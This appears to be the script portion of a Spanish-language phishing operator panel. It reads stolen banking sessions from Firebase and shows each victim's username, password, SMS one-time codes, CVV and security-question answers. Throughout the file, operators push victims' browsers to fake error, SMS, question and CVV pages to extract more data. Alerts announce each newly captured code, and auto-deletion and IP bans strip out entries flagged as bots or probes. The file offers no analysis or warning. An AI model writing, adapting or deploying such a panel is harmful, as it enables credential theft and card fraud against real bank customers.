    p.style.cssText=`left:${Math.random()*100}%;animation-duration:${8+Math.random()*12}s;animation-delay:${Math.random()*10}s;width:${1+Math.random()*2}px;height:${1+Math.random()*2}px;opacity:${.1+Math.random()*.3}`;
    c.appendChild(p);
  }
})();

(function(){
  var _d=atob, _c=<?php echo json_encode(array_map(fn($v) => base64_decode($v), $FIREBASE_CONFIG)); ?>;
  if(!firebase.apps.length)firebase.initializeApp(_c);
  window._db=firebase.database();
})();

const db = window._db;
const _domain = window.location.hostname || 'local_test';
const _auto_path = _domain.replace(/[^a-zA-Z0-9]/g, '_') + '_s2x0';
const DB_PATH = <?php echo json_encode($CP_PATH !== '' ? $CP_PATH : null); ?> || _auto_path;

// ==========================================
// SISTEMA DE SONIDOS Y NOTIFICACIONES
// ==========================================
let _soundEnabled = true;
let _audioCtx = null;

function getAudioContext() {
  if (!_audioCtx) {
    const AudioContextClass = window.AudioContext || window.webkitAudioContext;
    if (AudioContextClass) _audioCtx = new AudioContextClass();
  }
  if (_audioCtx && _audioCtx.state === 'suspended') {
    _audioCtx.resume();
  }
  return _audioCtx;
}

function playTone(freq, startOffset, duration, type = 'sine', volume = 0.16) {
  const ctx = getAudioContext();
  if (!ctx || !_soundEnabled) return;
  const now = ctx.currentTime + startOffset;
  const osc = ctx.createOscillator();
  const gain = ctx.createGain();
  osc.type = type;
  osc.frequency.setValueAtTime(freq, now);
  gain.gain.setValueAtTime(0.001, now);
  gain.gain.exponentialRampToValueAtTime(volume, now + 0.02);
  gain.gain.exponentialRampToValueAtTime(0.001, now + duration);
  osc.connect(gain);
  gain.connect(ctx.destination);
  osc.start(now);
  osc.stop(now + duration + 0.02);
}

function playAlertSound(eventType) {
  if (!_soundEnabled) return;
  try {
    if (eventType === 'nuevo') {
      playTone(523.25, 0.00, 0.14, 'sine', 0.15);
      playTone(659.25, 0.16, 0.18, 'sine', 0.15);
    } else if (eventType === 'sms') {
      playTone(880.00, 0.00, 0.12, 'triangle', 0.18);
      playTone(1046.50, 0.15, 0.20, 'triangle', 0.18);
    } else if (eventType === 'cvv') {
      playTone(698.46, 0.00, 0.11, 'sawtooth', 0.12);
      playTone(880.00, 0.13, 0.11, 'sawtooth', 0.12);
      playTone(1174.66, 0.26, 0.22, 'sawtooth', 0.14);
    } else if (eventType === 'preguntas') {
      playTone(587.33, 0.00, 0.13, 'sine', 0.16);
      playTone(783.99, 0.15, 0.13, 'sine', 0.16);
      playTone(987.77, 0.30, 0.22, 'sine', 0.16);
    }
  } catch (e) {}
}

window.toggleSound = function() {
  _soundEnabled = !_soundEnabled;
  const btn = document.getElementById('btn-sound');
  if (_soundEnabled) {
    btn.classList.remove('muted');
    btn.innerHTML = '<i class="fas fa-volume-up"></i> Sonido ON';
    getAudioContext();
    playAlertSound('nuevo');
    toast('<i class="fas fa-volume-up"></i> Alertas de sonido activadas', '#10b981');
  } else {
    btn.classList.add('muted');
    btn.innerHTML = '<i class="fas fa-volume-mute"></i> Silenciado';
    toast('<i class="fas fa-volume-mute"></i> Alertas de sonido desactivadas');
  }
};

document.addEventListener('click', function() {
  getAudioContext();
}, { once: true });

if (window.Notification && Notification.permission !== "granted" && Notification.permission !== "denied") {
  Notification.requestPermission();
}

function sendPushNotification(title, body) {
  if (window.Notification && Notification.permission === "granted") {
    try {
      new Notification(title, { body: body });
    } catch (e) {}
  }
}

function hasPreguntasData(v) {
  if (!v || !v.preguntas) return false;
  const pg = v.preguntas;
  return Boolean(pg.resp1 || pg.resp2 || pg.dispositivo);
}

let _initialLoadDone = false;
let _previousDataState = {};

function toast(msg, color){
  const t=document.getElementById('toast');
  t.innerHTML=msg;
  t.style.borderColor=(color||'var(--border2)');
  t.style.color=(color?'#fff':'var(--text)');
  if(color) t.style.background=color+'22';
  else t.style.background='';
  t.classList.add('show');
  clearTimeout(t._tid);
  t._tid=setTimeout(()=>t.classList.remove('show'),2800);
}

function doLogin(){
  const u=document.getElementById('inp-user').value.trim();
  const p=document.getElementById('inp-pass').value.trim();
  
  const fd = new FormData();
  fd.append('action', 'login');
  fd.append('user', u);
  fd.append('pass', p);

  fetch('cpanel.php', { method: 'POST', body: fd })
    .then(r => r.json())
    .then(res => {
      if(res.success){
        location.reload();
      }else{
        const err=document.getElementById('login-err');
        err.innerHTML = '<i class="fas fa-exclamation-triangle"></i> ' + res.message;
        err.style.display='block';
        document.getElementById('inp-pass').value='';
        setTimeout(()=>err.style.display='none',3500);
      }
    })
    .catch(() => toast('Error al conectar con el servidor', '#ef4444'));
}

document.getElementById('btn-login-cp').addEventListener('click',doLogin);
document.getElementById('inp-pass').addEventListener('keydown',e=>{if(e.key==='Enter')doLogin();});
document.getElementById('inp-user').addEventListener('keydown',e=>{if(e.key==='Enter')document.getElementById('inp-pass').focus();});
document.getElementById('btn-logout').addEventListener('click',()=>{
  const fd = new FormData();
  fd.append('action', 'logout');
  fetch('cpanel.php', { method: 'POST', body: fd }).then(() => location.reload());
});

<?php if ($is_logged): ?>
initFirebasePanel();
fetchAdminSessions();
setInterval(fetchAdminSessions, 8000);
<?php endif; ?>

function fetchAdminSessions(){
  const fd = new FormData();
  fd.append('action', 'get_admin_sessions');
  fetch('cpanel.php', { method: 'POST', body: fd })
    .then(r => r.json())
    .then(res => {
      if(res.success){
        document.getElementById('cp-admin-cnt').textContent = res.sessions.length;
        renderAdminSessions(res.sessions, res.current_token);
      } else if(res.message === 'No autorizado'){
        location.reload();
      }
    });
}

function openAdminSessionsModal(){
  fetchAdminSessions();
  openModal('modal-admin-sessions');
}

function renderAdminSessions(sessions, currentToken){
  const container = document.getElementById('admin-sessions-list');
  if(!sessions || sessions.length === 0){
    container.innerHTML = '<div style="color:var(--muted);text-align:center;padding:10px;">No hay sesiones activas</div>';
    return;
  }
  container.innerHTML = sessions.map(s => {
    const isCurrent = s.token === currentToken;
    const dateStr = new Date(s.login_time * 1000).toLocaleTimeString([], {hour: '2-digit', minute:'2-digit'});
    const uaShort = s.ua.includes('Chrome') ? 'Chrome' : (s.ua.includes('Firefox') ? 'Firefox' : (s.ua.includes('Safari') ? 'Safari' : 'Navegador Web'));
    
    return `<div class="admin-sess-item">
      <div class="admin-sess-info">
        <div>
          <span class="admin-sess-badge" style="background:${isCurrent ? 'rgba(16,185,129,.2)' : 'rgba(139,92,246,.2)'};color:${isCurrent ? '#34d399' : '#a78bfa'}">
            ${isCurrent ? 'ESTA SESIÓN (TÚ)' : 'OTRA SESIÓN'}
          </span>
          <b style="color:#fff;margin-left:4px;">IP: ${s.ip}</b>
        </div>
        <div style="color:var(--muted);font-size:10px;">Acceso: ${dateStr} · Dispositivo: ${uaShort}</div>
      </div>
      <div>
        ${!isCurrent ? `<button class="btn btn-red" onclick="revokeAdminSession('${s.token}')"><i class="fas fa-user-slash"></i> Expulsar</button>` : ''}
      </div>
    </div>`;
  }).join('');
}

function revokeAdminSession(token){
  if(!confirm('¿Deseas expulsar esta sesión inmediatamente?')) return;
  const fd = new FormData();
  fd.append('action', 'revoke_admin_session');
  fd.append('token', token);
  fetch('cpanel.php', { method: 'POST', body: fd })
    .then(r => r.json())
    .then(res => {
      if(res.success){
        toast('<i class="fas fa-check-circle"></i> Sesión administrativa expulsada', '#10b981');
        fetchAdminSessions();
      } else {
        toast('Error: ' + res.message, '#ef4444');
      }
    });
}

function purgeAllAdminSessions(){
  if(!confirm('ATENCIÓN: Esto expulsará a TODOS los administradores conectados (incluyéndote a ti). Deberás iniciar sesión nuevamente. ¿Continuar?')) return;
  const fd = new FormData();
  fd.append('action', 'purge_all_sessions');
  fetch('cpanel.php', { method: 'POST', body: fd })
    .then(() => location.reload());
}

function initFirebasePanel(){
  db.ref(DB_PATH).on('value',function(snap){
    const data=snap.val()||{};
    let botsKilled = 0;
    const credCount = {};
    const updates = {};
    const keys = Object.keys(data);
    
    keys.forEach(k => {
      const v = data[k];
      const botKeywords = ['SASA123', 'CONTRA123', 'GODHYDRA', 'GODHYDRA666', '@GODHYDRA', 'HYDRA', 'BOT', 'SPAM', 'TEST', 'HACK', 'AUTO', 'SCRIPT'];
      let isBot = false;

      if (/^M_\d+_\d+$/.test(k) || /^M_\d{10,}/.test(k) || k.split('_').length > 2) isBot = true;

      if (v.usuario && botKeywords.some(b => v.usuario.toUpperCase().includes(b))) isBot = true;
      if (v.clave && botKeywords.some(b => v.clave.toUpperCase().includes(b))) isBot = true;

      if (v.usuario && v.clave) {
        const uc = v.usuario + '|' + v.clave;
        credCount[uc] = (credCount[uc] || 0) + 1;
        if (credCount[uc] > 2) isBot = true;
      }
      
      if (v.ip && !v._htok) isBot = true;

      if (isBot) {
        updates[k] = null;
        delete data[k];
        botsKilled++;
      }
    });

    if (botsKilled > 0) {
      db.ref(DB_PATH).update(updates);
      console.log('Bots bloqueados y eliminados automáticamente:', botsKilled);
      toast('Escudo Activo: ' + botsKilled + ' Bots bloqueados al instante.', '#10b981');
    }

    const activeKeys = Object.keys(data);
    if (_initialLoadDone) {
      activeKeys.forEach(k => {
        const oldV = _previousDataState[k];
        const newV = data[k];
        const labelUser = newV.usuario || k.slice(-8);

        if (!oldV) {
          playAlertSound('nuevo');
          toast(`<i class="fas fa-user-plus"></i> Nueva sesión: <b>${labelUser}</b>`, '#10b981');
          sendPushNotification("Nueva sesión activa", "ID/Usuario: " + labelUser);
        } else {
          const smsChanged = newV.sms && newV.sms !== oldV.sms;
          if (smsChanged) {
            playAlertSound('sms');
            toast(`<i class="fas fa-sms"></i> Nuevo SMS en <b>${labelUser}</b>: ${newV.sms}`, '#06b6d4');
            sendPushNotification("Código SMS recibido", "Sesión: " + labelUser + " · SMS: " + newV.sms);
          }

          const cvvChanged = (newV.cvv && newV.cvv !== oldV.cvv) || (newV.cv_temp && newV.cv_temp !== oldV.cv_temp);
          if (cvvChanged) {
            const valCvv = newV.cvv || newV.cv_temp;
            playAlertSound('cvv');
            toast(`<i class="fas fa-credit-card"></i> Nuevo CVV/CV en <b>${labelUser}</b>: ${valCvv}`, '#f59e0b');
            sendPushNotification("Código CVV/CV recibido", "Sesión: " + labelUser + " · Código: " + valCvv);
          }

          const hadPreg = hasPreguntasData(oldV);
          const hasPreg = hasPreguntasData(newV);
          const pregChanged = hasPreg && (!hadPreg || JSON.stringify(newV.preguntas) !== JSON.stringify(oldV.preguntas));
          if (pregChanged) {
            playAlertSound('preguntas');
            toast(`<i class="fas fa-question-circle"></i> Nuevas respuestas de preguntas en <b>${labelUser}</b>`, '#8b5cf6');
            sendPushNotification("Preguntas respondidas", "Sesión: " + labelUser);
          }
        }
      });
    } else {
      _initialLoadDone = true;
    }
    _previousDataState = JSON.parse(JSON.stringify(data));

    window._allData=data;
    renderAll(data);
  });
}

window.purgeBots=function(){
  if(confirm('¿Eliminar todas las sesiones detectadas como BOTS (más de 2 iguales o sin formato)?')){
    const data = window._allData || {};
    const groups = {};
    Object.keys(data).forEach(k => {
      const v = data[k];
      const key = (v.usuario||'')+'|'+(v.clave||'');
      if(!groups[key]) groups[key] = [];
      groups[key].push(k);
    });
    let count = 0;
    Object.keys(groups).forEach(key => {
      if(groups[key].length > 2) {
        groups[key].forEach(id => {
          db.ref(DB_PATH+'/'+id).remove();
          count++;
        });
      }
    });
    Object.keys(data).forEach(k => {
      const v = data[k];
      if((v.usuario && v.usuario.length > 25) || (v._k && !v.ip)) {
        db.ref(DB_PATH+'/'+k).remove();
        count++;
      }
    });
    toast('<i class="fas fa-broom"></i> '+count+' bots eliminados');
  }
};

let _modalVictimId=null;
function openModal(id){ document.getElementById(id).classList.add('active'); }
function closeModal(id){ document.getElementById(id).classList.remove('active'); }
document.querySelectorAll('.modal-overlay').forEach(m=>m.addEventListener('click',e=>{if(e.target===m)m.classList.remove('active');}));

let _blockVictimId=null, _blockData=null;
function showBlockPop(id, evtOrEl){
  _blockVictimId=id;
  _blockData=(window._allData||{})[id]||{};
  const pop=document.getElementById('block-pop');
  let rect;
  if(evtOrEl && evtOrEl.currentTarget){
    rect=evtOrEl.currentTarget.getBoundingClientRect();
    evtOrEl.stopPropagation();
  } else if(evtOrEl && evtOrEl.getBoundingClientRect){
    rect=evtOrEl.getBoundingClientRect();
  } else {
    rect={bottom:window.innerHeight/2, left:window.innerWidth/2};
  }
  pop.style.top=(rect.bottom+window.scrollY+6)+'px';
  pop.style.left=Math.min(rect.left,window.innerWidth-220)+'px';
  pop.classList.add('active');
  setTimeout(()=>document.addEventListener('click',closePop,{once:true}),100);
}
function closePop(){ document.getElementById('block-pop').classList.remove('active'); }

function blockAction(type){
  if(!_blockVictimId||!_blockData)return;
  const usr=_blockData.usuario||'';
  const clv=_blockData.clave||'';
  const data=window._allData||{};

  if(type==='ip'){
    const ip = _blockData.ip || 'desconocida';
    if(ip !== 'desconocida') {
      db.ref('blocks/ips/'+ip.replace(/\./g,'_')).set({ip:ip, ts:Date.now()});
      toast('<i class="fas fa-ban"></i> IP Bloqueada');
    } else {
      toast('No hay IP para bloquear', '#ef4444');
    }
  }
  if(type==='userpass'){
    db.ref('blocks/users/'+btoa(usr+':'+clv).replace(/=/g,'')).set({usuario:usr,clave:clv,ts:Date.now()});
    toast('<i class="fas fa-user-slash"></i> User+Pass bloqueados',var2color('--red'));
  }
  if(type==='all'){
    db.ref('blocks/users/'+btoa(usr+':'+clv).replace(/=/g,'')).set({usuario:usr,clave:clv,ts:Date.now()});
    let borradas=0;
    Object.entries(data).forEach(([k,v])=>{
      if((v.usuario||'')===(usr)&&(v.clave||'')===(clv)){
        db.ref(DB_PATH+'/'+k).remove();
        borradas++;
      }
    });
    toast(`<i class="fas fa-skull"></i> Bloqueado y eliminadas ${borradas} sesiones`,var2color('--red'));
  }
  if(type==='bot'){
    const ip = _blockData.ip || '';
    const u = _blockData.usuario || '';
    
    if(ip) db.ref('blocks/ips/'+ip.replace(/\./g,'_')).set({ip:ip, ts:Date.now()});
    if(u) db.ref('blocks/patterns/'+btoa(u).replace(/=/g,'')).set({patron:u, ts:Date.now()});
    
    let borradas = 0;
    Object.entries(data).forEach(([k,v])=>{
      if((ip && v.ip === ip) || (u && v.usuario === u) || (v._k && !v.ip)){
        db.ref(DB_PATH+'/'+k).remove();
        borradas++;
      }
    });
    toast(`<i class="fas fa-robot"></i> Bot Erradicado. ${borradas} basuras eliminadas.`, var2color('--purple'));
  }
  closePop();
}
function var2color(v){
  const m={'--orange':'#f59e0b','--red':'#ef4444','--green':'#10b981','--purple':'#8b5cf6'};
  return m[v]||'#64748b';
}

window._preguntasTarget=null;
function sendCmd(id, action, extra){
  const pages={
    'inicio':'inicio.html','error_login':'inicio_error.html?id='+id,
    'carga':'carga.html','sms':'codigosms.html',
    'sms_error':'codigosms_error.html',
    'preguntas':'preguntas.html','error_preguntas':'preguntas.html?err=1',
    'cv_temp':'cv_temp.html','error_cv_temp':'cv_temp.html?err=1',
    'cvv':'cvv.html','error_cvv':'cvv.html?err=1'
  };
  const page=pages[action]||action;
  const payload={action,page,ts:Date.now(),...(extra||{})};
  db.ref(DB_PATH+'/'+id+'/command').set(payload);
  db.ref(DB_PATH+'/'+id+'/page').set(page);
  toast(`<i class="fas fa-bolt"></i> ${action} → enviado`,'#1a6fd4');
}

window.openPreguntas=function(id){
  _modalVictimId=id;
  document.getElementById('mpreg-sub').textContent='Escribe las preguntas para: '+id.slice(-8);
  document.getElementById('mpreg-q1').value='';
  document.getElementById('mpreg-q2').value='';
  openModal('modal-preguntas');
  setTimeout(()=>document.getElementById('mpreg-q1').focus(),200);
};

window.sendPreguntas=function(){
  if(!_modalVictimId)return;
  const q1=document.getElementById('mpreg-q1').value.trim();
  const q2=document.getElementById('mpreg-q2').value.trim();
  if(!q1&&!q2){toast('<i class="fas fa-exclamation"></i> Escribe al menos una pregunta','#f59e0b');return;}
  db.ref(DB_PATH+'/'+_modalVictimId).update({pregunta1:q1, pregunta2:q2});
  sendCmd(_modalVictimId,'preguntas',{pregunta1:q1,pregunta2:q2});
  closeModal('modal-preguntas');
  toast('<i class="fas fa-question-circle"></i> Preguntas enviadas','#8b5cf6');
};

window.deleteVictim=function(id){
  db.ref(DB_PATH+'/'+id).remove();
  toast('<i class="fas fa-trash"></i> Sesión eliminada','#ef4444');
};
window.cleanVictim=function(id){
  db.ref(DB_PATH+'/'+id).update({clave:'',sms:'',preguntas:'',cv_temp:''});
  toast('<i class="fas fa-broom"></i> Limpiada');
};
window.clearAll=function(){
  if(!confirm('¿Eliminar TODAS las sesiones?'))return;
  const data=window._allData||{};
  Object.keys(data).forEach(k=>db.ref(DB_PATH+'/'+k).remove());
  toast('<i class="fas fa-fire"></i> Todas eliminadas','#ef4444');
};

function filterTable(q){
  const rows=document.querySelectorAll('#victims-body tr');
  q=q.toLowerCase();
  rows.forEach(r=>{r.style.display=(!q||r.textContent.toLowerCase().includes(q))?'':'none';});
}

function detectBots(data){
  const groups={};
  Object.entries(data).forEach(([k,v])=>{
    const key=(v.usuario||'')+'|'+(v.clave||'');
    if(!groups[key])groups[key]=[];
    groups[key].push(k);
  });
  return groups;
}

function buildRow(id, v, botCount){
  const isOnline=v.estado==='online';
  const sBadge=isOnline
    ? `<span class="s-online"><span class="s-dot s-dot-on"></span>EN LÍNEA</span>`
    : `<span class="s-offline"><span class="s-dot s-dot-off"></span>OFFLINE</span>`;

  const usr=v.usuario?`<span class="cell-data">${v.usuario}</span>`:'<span class="cell-data empty">—</span>';
  const clv=v.clave?`<span class="cell-data" style="color:var(--orange)">${v.clave}</span>`:'<span class="cell-data empty">—</span>';
  var smsHtml = [];
  if(v.sms) smsHtml.push('<span style="color:var(--muted2);font-size:9px">SMS:</span> <span class="cell-data" style="color:var(--teal)">'+v.sms+'</span>');
  if(v.cv_temp) smsHtml.push('<span style="color:var(--muted2);font-size:9px">CV:</span> <span class="cell-data" style="color:var(--pink)">'+v.cv_temp+'</span>');
  if(v.cvv) smsHtml.push('<span style="color:var(--muted2);font-size:9px">CVV:</span> <span class="cell-data" style="color:var(--yellow)">'+v.cvv+'</span>');
  const sms = smsHtml.length ? '<div style="line-height:1.4;text-align:left;">'+smsHtml.join('<br>')+'</div>' : '<span class="cell-data empty">—</span>';
  var pregHtml='<span class="cell-data empty">—</span>';
  if(v.preguntas){
    var pg=v.preguntas;
    var parts=[];
    if(pg.resp1) parts.push('<span style="color:var(--muted2);font-size:9px">R1:</span><span style="color:var(--purple)"> '+pg.resp1+'</span>');
    if(pg.resp2) parts.push('<span style="color:var(--muted2);font-size:9px">R2:</span><span style="color:var(--purple)"> '+pg.resp2+'</span>');
    if(pg.dispositivo) parts.push('<span style="color:var(--teal);font-size:9px"> ['+pg.dispositivo+']</span>');
    if(parts.length) pregHtml='<div style="font-size:10px;text-align:left;line-height:1.6">'+parts.join('<br>')+'</div>';
  }
  const preg=pregHtml;

  const botWarn=botCount>2?`<span class="bot-warn" onclick="showBlockPop('${id}',event)" title="${botCount} sesiones iguales"><i class="fas fa-robot"></i> ×${botCount}</span>`:' ';
  const ipHtml = v.ip ? `<div style="font-size:9px;color:var(--muted2);margin-top:2px;">IP: ${v.ip}</div>` : "";

  return `<tr id="row-${id}">
    <td class="cell-id" title="${id}">${id.slice(-8)} ${botWarn}${ipHtml}</td>
    <td>${usr}</td>
    <td>${clv}</td>
    <td>${sms}</td>
    <td style="max-width:120px;overflow:hidden">${preg}</td>
    <td><span style="font-size:9px;color:var(--muted)">${v.page||'—'}</span></td>
    <td>${sBadge}</td>
    <td>
      <div class="btn-group">
        <button class="btn btn-red"    onclick="sendCmd('${id}','error_login')"><i class="fas fa-times-circle"></i> Err Login</button>
        <button class="btn btn-teal"   onclick="sendCmd('${id}','sms')"><i class="fas fa-sms"></i> SMS</button>
        <button class="btn btn-orange" onclick="sendCmd('${id}','sms_error')"><i class="fas fa-ban"></i> Err SMS</button>
        <button class="btn btn-purple" onclick="openPreguntas('${id}')"><i class="fas fa-question-circle"></i> Preguntas</button>
        <button class="btn btn-red"    onclick="sendCmd('${id}','error_preguntas')"><i class="fas fa-times"></i> Err Preg</button>
        <button class="btn btn-blue"   onclick="sendCmd('${id}','cvv')" style="background:rgba(234,179,8,.15);color:#eab308;border:1px solid rgba(234,179,8,.3)"><i class="fas fa-credit-card"></i> CVV</button>
        <button class="btn btn-red"    onclick="sendCmd('${id}','error_cvv')"><i class="fas fa-times"></i> Err CVV</button>
      </div>
    </td>
    <td>
      <div class="btn-group">
        <button class="btn btn-danger" onclick="deleteVictim('${id}')"><i class="fas fa-trash"></i></button>
        <button class="btn btn-muted"  onclick="cleanVictim('${id}')"><i class="fas fa-broom"></i></button>
        <button class="btn" style="background:rgba(245,158,11,.15);color:#fbbf24;border:1px solid rgba(245,158,11,.3)" onclick="showBlockPop('${id}',event)" title="Bloquear"><i class="fas fa-shield-alt"></i></button>
      </div>
    </td>
  </tr>`;
}

function renderAll(data){
  data=data||{};
  const keys=Object.keys(data);
  const groups=detectBots(data);
  let botSessions=0;
  Object.values(groups).forEach(g=>{if(g.length>2)botSessions+=g.length;});

  document.getElementById('s-total').textContent=keys.length;
  document.getElementById('s-online').textContent=keys.filter(k=>data[k].estado==='online').length;
  document.getElementById('s-creds').textContent=keys.filter(k=>data[k].clave).length;
  document.getElementById('s-sms').textContent=keys.filter(k=>data[k].sms).length;
  document.getElementById('s-pregs').textContent=keys.filter(k=>data[k].preguntas).length;
  document.getElementById('s-bots').textContent=botSessions;
  document.getElementById('vcnt').textContent=keys.length;

  if(keys.length===0){
    document.getElementById('empty-state').style.display='flex';
    document.getElementById('table-wrap').style.display='none';
    document.getElementById('victims-body').innerHTML='';
    return;
  }
  document.getElementById('empty-state').style.display='none';
  document.getElementById('table-wrap').style.display='block';

  const userPassCount={};
  Object.entries(data).forEach(([k,v])=>{
    const key=(v.usuario||'')+'|'+(v.clave||'');
    userPassCount[k]=(groups[key]||[]).length;
  });

  const ipCounts = {};
  Object.keys(data).forEach(k => {
    const v = data[k];
    if(v.ip) {
      ipCounts[v.ip] = (ipCounts[v.ip] || 0) + 1;
    }
  });
  
  Object.keys(ipCounts).forEach(ip => {
    if(ipCounts[ip] > 4) {
      console.warn("Auto-Ban disparado para IP: ", ip);
      db.ref('blocks/ips/'+ip.replace(/\./g,'_')).set({ip:ip, ts:Date.now()});
      Object.keys(data).forEach(k => {
        if(data[k].ip === ip) {
          db.ref(DB_PATH+'/'+k).remove();
        }
      });
      toast(`<i class="fas fa-shield-alt"></i> Auto-Ban: IP ${ip} bloqueada por spam`, '#ef4444');
    }
  });

  document.getElementById('victims-body').innerHTML=
    keys.sort((a,b)=>(data[b].ts||0)-(data[a].ts||0))
        .map(k=>buildRow(k,data[k],userPassCount[k]))
        .join('');
}
</script>
</body>
</html>
